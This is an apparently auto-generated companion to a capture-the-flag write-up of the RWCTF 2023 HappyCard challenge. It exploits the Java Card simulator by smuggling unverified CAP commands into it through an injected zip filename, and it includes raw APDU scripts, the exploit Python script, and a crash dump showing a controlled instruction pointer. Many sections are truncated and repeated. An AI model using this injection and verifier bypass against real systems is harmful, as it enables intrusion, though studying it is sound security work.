# pwn happycard

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A12EEB5D8636CA9E`
> Repository: pwning/public-writeup
> Original path: rwctf2023/pwn_happycard/README.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/rwctf2023/pwn_happycard/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Rwctf 2023
**Difficulty:** 

## Description

The main purpose of the entrypoint.sh is to build a script and run it against the simulator. The generated script starts by installing the safe Applet from hello.cap (AID 0xAA 0xBB 0xCC 0xDD 0xEE 0xAA), then selects that applet and provides the applet-specific APDU 0x88 0x88 0x00 0x00 0x30 $FLAG 0x7f. This triggers the process method in safe to store the flag into the buffer variable, which will be stored to non-volatile memory on the card. It then switches back to the Installer and installs additional (attacker-provided) .cap files from /upload. It installs a single attacker-provided Applet (AID 0xAA 0xBB 0xCC 0xDD 0xEE 0xFF), selects it, and provides the APDU 0x88 0x66 0x00 0x00 0x00 0x7f. Due to the firewall, we cannot access anything within the safe Applet from our own Applet. Therefore, we will have to break the Java Card runtime somehow. However, all of the .cap files we submit to

## Concept

The main purpose of the entrypoint.sh is to build a script and run it against the simulator. The generated script starts by installing the safe Applet from hello.cap (AID 0xAA 0xBB 0xCC 0xDD 0xEE 0xAA), then selects that applet and provides the applet-specific APDU 0x88 0x88 0x00 0x00 0x30 $FLAG 0x7f. This triggers the process method in safe to store the flag into the buffer variable, which will be stored to non-volatile memory on the card. It then switches back to the Installer and installs additional (attacker-provided) .cap files from /upload. It installs a single attacker-provided Applet (AID 0xAA 0xBB 0xCC 0xDD 0xEE 0xFF), selects it, and provides the APDU 0x88 0x66 0x00 0x00 0x00 0x7f. Due to the firewall, we cannot access anything within the safe Applet from our own Applet. Therefore, we will have to break the Java Card runtime somehow. However, all of the .cap files we submit to

## Objective

Reproduce the documented solution for pwn happycard and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- [RWCTF 2023] HappyCard
- [RWCTF 2023] HappyCard (command 2)
- [RWCTF 2023] HappyCard (command 3)
- The challenge

## Tools

python, file, docker

## Phases

### analysis: [RWCTF 2023] HappyCard

Writeup by @nneonneo. HappyCard was a pwn challenge in Real World CTF 2023. With a score of 425 and a total of four solves during the competition, it was a relatively difficult challenge. We solved the challenge with what is likely an unintended solution. We're provided with a server to pwn, as well as a Docker image containing the code running on the server. Connecting to the server prompts us to upload a tarball containing files to be placed into /upload, after which the Docker image will be l

```text
package com.rw.hello;

import javacard.framework.APDU;
import javacard.framework.Applet;
import javacard.framework.ISOException;
import javacard.framework.JCSystem;
import javacard.framework.Util;

public class safe extends Applet {
    private boolean isInit = false;
    private byte[] secret = new byte[48];

    public static void install(byte[] bArray, short bOffset, byte bLength) {
        new safe();
    }

    protected safe() {
        register();
    }

    public void process(APDU apdu) {
        byte[] buffer = apdu.getBuffer();
        if (buffer[0] != 0x00 || buffer[1] != (byte)0xA4) {
            if (buffer[0] == (byte)0x88 && buffer[1] == (byte)0x88) {
                if (buffer[4] != 48) {
                    ISOException.throwIt(26368); // SW_WRONG_LENGTH
                }
                if (this.isInit) {
                    ISOException.throwIt(27014); // SW_COMMAND_NOT_ALLOWED
                }
                JCSystem.beginTransaction();
                Util.arrayCopy(buffer, 5, this.secret, 0, 48);
                this.isInit = true;
                JCSystem.commitTransaction();
            } else if (buffer[0] == (byte)0x88 && buffer[1] == 0x66) {
                if (buffer[4] != 48) {
                    ISOException.throwIt(26368); // SW_WRONG_LENGTH
                }
                if (!this.isInit) {
                    ISOException.throwIt(27014); // SW_COMMAND_NOT_ALLOWED
                }
                JCSystem.beginTransaction();
                Util.arrayCopy(buffer, 5, this.secret, 0, 48);
                JCSystem.commitTransaction();
            }
        }
    }
}
```

**Expected:** JC_HOME_TOOLS=/java_card_tools/
JC_HOME_SIM=/wine/drive_c/Program\ Files/Oracle/Java\ Card\ Development\ Kit\ Simulator\ 3.1.0/

SIM_CP=$JC_HOME_TOOLS/lib/asm-8.0.1.jar:$JC_HOME_TOOLS/lib/commons-cli-1.4.jar:$JC_HOME_TOOLS/lib/commons-logging-1.2-9f99a00.jar:$JC_HOME_TOOLS/lib/json.jar:$JC_HOME_TOOLS/lib/tools.jar:$JC_HOME_SIM/lib/jctasks_simulator.jar:$JC_HOME_SIM/lib/tools_simulator.jar:$JC_HOME_SIM/lib/api_classic.jar:$JC_HOME_SIM/lib/api_classic_annotations.jar
TOOLS_CP=$JC_HOME_TOOLS/lib/asm-8.0.1.jar:$JC_HOME_TOOLS/lib/commons-cli-1.4.jar:$JC_HOME_TOOLS/lib/commons-logging-1.2-9f99a00.jar:$JC_HOME_TOOLS/lib/jctasks_tools.jar:$JC_HOME_TOOLS/lib/json.jar:$JC_HOME_TOOLS/lib/tools.jar:$JC_HOME_TOOLS/lib/api_classic-3.1.0.jar:$JC_HOME_TOOLS/lib/api_classic_annotations-3.1.0.jar

verifycap() {
	java -Djc.home="$JC_HOME_TOOLS" -classpath "$TOOLS_CP" com.sun.javacard.offcardverifier.Verifier -nobanner $@
}

scriptgen() {
	java -Djc.home="$JC_HOME_SIM" -classpath "$SIM_CP" com.sun.javacar

### analysis: [RWCTF 2023] HappyCard (command 2)

Writeup by @nneonneo. HappyCard was a pwn challenge in Real World CTF 2023. With a score of 425 and a total of four solves during the competition, it was a relatively difficult challenge. We solved the challenge with what is likely an unintended solution. We're provided with a server to pwn, as well as a Docker image containing the code running on the server. Connecting to the server prompts us to upload a tarball containing files to be placed into /upload, after which the Docker image will be l

Documented artifact:
package com.rw.hello;

final class safeStrings {
    static final byte[] AppletName = {115, 97, 102, 101}; // "safe"
    static final byte[] Package = {99, 111, 109, 46, 114, 119, 46, 104, 101, 108, 108, 111}; // "com.rw.hello"

    safeStrings() {
    }
}

**Expected:** JC_HOME_TOOLS=/java_card_tools/
JC_HOME_SIM=/wine/drive_c/Program\ Files/Oracle/Java\ Card\ Development\ Kit\ Simulator\ 3.1.0/

SIM_CP=$JC_HOME_TOOLS/lib/asm-8.0.1.jar:$JC_HOME_TOOLS/lib/commons-cli-1.4.jar:$JC_HOME_TOOLS/lib/commons-logging-1.2-9f99a00.jar:$JC_HOME_TOOLS/lib/json.jar:$JC_HOME_TOOLS/lib/tools.jar:$JC_HOME_SIM/lib/jctasks_simulator.jar:$JC_HOME_SIM/lib/tools_simulator.jar:$JC_HOME_SIM/lib/api_classic.jar:$JC_HOME_SIM/lib/api_classic_annotations.jar
TOOLS_CP=$JC_HOME_TOOLS/lib/asm-8.0.1.jar:$JC_HOME_TOOLS/lib/commons-cli-1.4.jar:$JC_HOME_TOOLS/lib/commons-logging-1.2-9f99a00.jar:$JC_HOME_TOOLS/lib/jctasks_tools.jar:$JC_HOME_TOOLS/lib/json.jar:$JC_HOME_TOOLS/lib/tools.jar:$JC_HOME_TOOLS/lib/api_classic-3.1.0.jar:$JC_HOME_TOOLS/lib/api_classic_annotations-3.1.0.jar

verifycap() {
	java -Djc.home="$JC_HOME_TOOLS" -classpath "$TOOLS_CP" com.sun.javacard.offcardverifier.Verifier -nobanner $@
}

scriptgen() {
	java -Djc.home="$JC_HOME_SIM" -classpath "$SIM_CP" com.sun.javacar

### analysis: [RWCTF 2023] HappyCard (command 3)

Writeup by @nneonneo. HappyCard was a pwn challenge in Real World CTF 2023. With a score of 425 and a total of four solves during the competition, it was a relatively difficult challenge. We solved the challenge with what is likely an unintended solution. We're provided with a server to pwn, as well as a Docker image containing the code running on the server. Connecting to the server prompts us to upload a tarball containing files to be placed into /upload, after which the Docker image will be l

Documented artifact:
Manifest-Version: 1.0
Runtime-Descriptor-Version: 3.0
Classic-Package-AID: //aid/AABBCCDDEE/00
Sealed: true
Application-Type: classic-applet
Created-By: 1.8.0_282 (AdoptOpenJDK)

Name: com/rw/hello
Java-Card-CAP-File-Version: 2.1
Java-Card-Package-AID: 0xaa:0xbb:0xcc:0xdd:0xee:0x00
Java-Card-Integer-Support-Required: FALSE
Java-Card-CAP-Creation-Time: Wed Dec 28 20:00:16 CST 2022
Java-Card-Imported-Package-2-AID: 0xa0:0x00:0x00:0x00:0x62:0x00:0x01
Java-Card-Converter-Provider: Oracle Corporation
Java-Card-Imported-Package-2-Version: 1.0
Java-Card-Applet-1-AID: 0xaa:0xbb:0xcc:0xdd:0xee:0xaa
Java-Card-Imported-Package-1-Version: 1.6
Java-Card-Package-Version: 1.0
Java-Card-Converter-Version:  [v3.0.5]
Java-Card-Applet-1-Name: safe
Java-Card-Package-Name: com.rw.hello
Java-Card-Imported-Package-1-AID: 0xa0:0x00:0x00:0x00:0x62:0x01:0x01

**Expected:** JC_HOME_TOOLS=/java_card_tools/
JC_HOME_SIM=/wine/drive_c/Program\ Files/Oracle/Java\ Card\ Development\ Kit\ Simulator\ 3.1.0/

SIM_CP=$JC_HOME_TOOLS/lib/asm-8.0.1.jar:$JC_HOME_TOOLS/lib/commons-cli-1.4.jar:$JC_HOME_TOOLS/lib/commons-logging-1.2-9f99a00.jar:$JC_HOME_TOOLS/lib/json.jar:$JC_HOME_TOOLS/lib/tools.jar:$JC_HOME_SIM/lib/jctasks_simulator.jar:$JC_HOME_SIM/lib/tools_simulator.jar:$JC_HOME_SIM/lib/api_classic.jar:$JC_HOME_SIM/lib/api_classic_annotations.jar
TOOLS_CP=$JC_HOME_TOOLS/lib/asm-8.0.1.jar:$JC_HOME_TOOLS/lib/commons-cli-1.4.jar:$JC_HOME_TOOLS/lib/commons-logging-1.2-9f99a00.jar:$JC_HOME_TOOLS/lib/jctasks_tools.jar:$JC_HOME_TOOLS/lib/json.jar:$JC_HOME_TOOLS/lib/tools.jar:$JC_HOME_TOOLS/lib/api_classic-3.1.0.jar:$JC_HOME_TOOLS/lib/api_classic_annotations-3.1.0.jar

verifycap() {
	java -Djc.home="$JC_HOME_TOOLS" -classpath "$TOOLS_CP" com.sun.javacard.offcardverifier.Verifier -nobanner $@
}

scriptgen() {
	java -Djc.home="$JC_HOME_SIM" -classpath "$SIM_CP" com.sun.javacar

### analysis: The challenge

The main purpose of the entrypoint.sh is to build a script and run it against the simulator. The generated script starts by installing the safe Applet from hello.cap (AID 0xAA 0xBB 0xCC 0xDD 0xEE 0xAA), then selects that applet and provides the applet-specific APDU 0x88 0x88 0x00 0x00 0x30 $FLAG 0x7f. This triggers the process method in safe to store the flag into the buffer variable, which will be stored to non-volatile memory on the card. It then switches back to the Installer and installs add

Documented artifact:
// com/pwning/library/javacard/Header.cap
0x80 0xB2 0x01 0x00 0x00 0x7F;
0x80 0xB4 0x01 0x00 0x13 0x01 0x00 0x10 0xDE 0xCA 0xFF 0xED 0x01 0x02 0x00 0x01 0x00 0x06 0xAA 0xBB 0xCC 0xDD 0xEE 0x03 0x7F;
0x80 0xBC 0x01 0x00 0x00 0x7F;

// com/pwning/library/javacard/Directory.cap
0x80 0xB2 0x02 0x00 0x00 0x7F;
0x80 0xB4 0x02 0x00 0x20 0x02 0x00 0x1F 0x00 0x10 0x00 0x1F 0x00 0x00 0x00 0x0B 0x00 0x02 0x00 0x01 0x00 0x01 0x00 0x0A 0x00 0x04 0x00 0x00 0x00 0x0C 0x00 0x00 0x00 0x00 0x00 0x00 0x01 0x7F;
0x80 0xB4 0x02 0x00 0x02 0x00 0x00 0x7F;
0x80 0xBC 0x02 0x00 0x00 0x7F;

// com/pwning/library/javacard/Import.cap
0x80 0xB2 0x04 0x00 0x00 0x7F;
0x80 0xB4 0x04 0x00 0x0E 0x04 0x00 0x0B 0x01 0x00 0x01 0x07 0xA0 0x00 0x00 0x00 0x62 0x00 0x01 0x7F;
0x80 0xBC 0x04 0x00 0x00 0x7F;

### analysis: The challenge (command 2)

The main purpose of the entrypoint.sh is to build a script and run it against the simulator. The generated script starts by installing the safe Applet from hello.cap (AID 0xAA 0xBB 0xCC 0xDD 0xEE 0xAA), then selects that applet and provides the applet-specific APDU 0x88 0x88 0x00 0x00 0x30 $FLAG 0x7f. This triggers the process method in safe to store the flag into the buffer variable, which will be stored to non-volatile memory on the card. It then switches back to the Installer and installs add

Documented artifact:
// com/pwning
0x80 0xBA 0x00 0x00 0x00 0x7F;
/Header.cap
0x80 0xB2 0x01 0x00 0x00 0x7F;
0x80 0xB4 0x01 0x00 0x13 0x01 0x00 0x10 0xDE 0xCA 0xFF 0xED 0x01 0x02 0x00 0x01 0x00 0x06 0xAA 0xBB 0xCC 0xDD 0xEE 0x03 0x7F;
0x80 0xBC 0x01 0x00 0x00 0x7F;

### analysis: The challenge (command 3)

The main purpose of the entrypoint.sh is to build a script and run it against the simulator. The generated script starts by installing the safe Applet from hello.cap (AID 0xAA 0xBB 0xCC 0xDD 0xEE 0xAA), then selects that applet and provides the applet-specific APDU 0x88 0x88 0x00 0x00 0x30 $FLAG 0x7f. This triggers the process method in safe to store the flag into the buffer variable, which will be stored to non-volatile memory on the card. It then switches back to the Installer and installs add

```python
import shutil
import zipfile

shutil.copy("library.cap", "upload/exploit.cap")
commands = [
    # finish uploading the original cap file
    # ConstantPool.cap
    "0x80 0xB2 0x05 0x00 0x00 0x7F;",
    "0x80 0xB4 0x05 0x00 0x05 0x05 0x00 0x02 0x00 0x00 0x7F;",
    "0x80 0xBC 0x05 0x00 0x00 0x7F;",
    # RefLocation.cap
    "0x80 0xB2 0x09 0x00 0x00 0x7F;",
    "0x80 0xB4 0x09 0x00 0x07 0x09 0x00 0x04 0x00 0x00 0x00 0x00 0x7F;",
    "0x80 0xBC 0x09 0x00 0x00 0x7F;",
    # finalize upload of original cap file
    "0x80 0xBA 0x00 0x00 0x00 0x7F;",
]
# add malicious (unverified) cap file(s) and any additional commands
commands += [row.strip() for row in open("hack.script") if row.strip() and not row.startswith("//")]

# convert commands to a file path
filename = "com/[*]\noutput on;"
for command in commands:
    command = " ".join(str(int(c, 0)) for c in command.rstrip(";").split())
    filename += "/* */" + command + ";"
filename += "/export.cap"

zf = zipfile.ZipFile("upload/exploit.cap", "a")
zf.writestr(filename, b"dummy")
```

### exploitation: Exploiting the simulator

The Java Card simulator has a large number of documented vulnerabilities, most of which apparently aren't considered serious as the simulator is not intended for production use. Almost all of these bugs are mitigated by using the off-card verifier, which we've now bypassed. This paper (https://security-explorations.com/materials/SE-2019-01-ORACLE.pdf) and the accompanying code package (https://packetstormsecurity.com/files/download/153293/se-2019-01-codes.zip) describe several such vulnerabiliti

```c
int _swap_x()
{
  int v0; // ebx
  int result; // eax
  __int16 v2[4]; // [esp+14h] [ebp-14h] BYREF
  char v3; // [esp+1Ch] [ebp-Ch]
  char v4; // [esp+1Dh] [ebp-Bh]
  char Byte; // [esp+1Eh] [ebp-Ah]
  unsigned __int8 i; // [esp+1Fh] [ebp-9h]

  memset(v2, 0, 4u);
  Byte = fetchByte();
  v4 = Byte >> 4;
  v3 = Byte & 0xF;
  for ( i = 0; i = v3 )
      break;
    pushShort(v2[v3 + v4 - i - 1]);
  }
  return result;
}
```

### exploitation: Exploiting the simulator (command 2)

The Java Card simulator has a large number of documented vulnerabilities, most of which apparently aren't considered serious as the simulator is not intended for production use. Almost all of these bugs are mitigated by using the off-card verifier, which we've now bypassed. This paper (https://security-explorations.com/materials/SE-2019-01-ORACLE.pdf) and the accompanying code package (https://packetstormsecurity.com/files/download/153293/se-2019-01-codes.zip) describe several such vulnerabiliti

Documented artifact:
wine: Unhandled page fault on read access to 33445566 at address 33445566 (thread 0024), starting debugger...
Unhandled exception: page fault on read access to 0x33445566 in 32-bit code (0x33445566).
Register dump:
 CS:0023 SS:002b DS:002b ES:002b FS:006b GS:0063
 EIP:33445566 ESP:006dfdf0 EBP:778899aa EFLAGS:00010206(  R- --  I   - -P- )
 EAX:0000000d EBX:bbccbbcc ECX:00001a00 EDX:0000000d
 ESI:00000000 EDI:00000000
Stack dump:
0x006dfdf0:  000434f9 000434f9 00000001 00010000
0x006dfe00:  00000000 00000000 006dfe00 00426005
0x006dfe10:  00005c48 00824000 0000645c ffffffff
0x006dfe20:  00025800 3fffe000 006dfe58 00417e34
0x006dfe30:  00006da6 00000005 00000000 00000000
0x006dfe40:  0000000f 00000000 006dfe98 00000000
Backtrace:
=>0 0x33445566 (0x778899aa)
0x33445566: -- no code accessible --
Modules:
Module    Address            Debug info    Name (11 modules)
PE      400000-  4d2000    Deferred        cref_t1
PE    61740000-61832000    Deferred        advapi32
P

## Source

- Repository: `pwning/public-writeup`
- Path: `rwctf2023/pwn_happycard/README.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/rwctf2023/pwn_happycard/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
